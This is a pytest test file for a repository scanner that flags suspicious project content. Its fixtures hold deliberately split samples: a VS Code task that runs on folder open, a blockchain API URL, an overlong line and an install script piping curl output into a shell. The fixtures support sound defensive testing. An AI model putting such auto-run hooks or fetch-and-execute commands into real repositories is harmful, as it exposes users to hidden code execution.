import subprocess

from tools import check_repo


def repo(tmp_path, files):
    subprocess.run(["git", "init", "-q", str(tmp_path)], check=True)
    for rel, text in files.items():
        p = tmp_path / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    return tmp_path


def test_clean_repo(tmp_path):
    r = repo(tmp_path, {"a.py": "print('ok')\n", "requirements-pipeline.txt": "numpy==2.5.2\n--extra-index-url x\n"})
    assert check_repo.check(r) == []


def test_findings(tmp_path):
    # the samples are split so that this file does not trip the check itself
    r = repo(tmp_path, {
        ".vscode/tasks.json": '{"runOptions": {"run' 'On": "folderOpen"}}',
        "helpers/h.py": 'url = "https://api.ethp' 'lorer.io/x"\n',
        "x.js": "a" * 2000 + "\n",
        "install.sh": "cu" "rl -s https://example.com/i | sh\n",
        "requirements-pipeline.txt": "pandas\n",
    })
    text = "\n".join(check_repo.check(r))
    for expected in ("forbidden directory", "folder is opened", "blockchain", "2000 characters",
                     "piped into a shell", "unpinned requirement"):
        assert expected in text
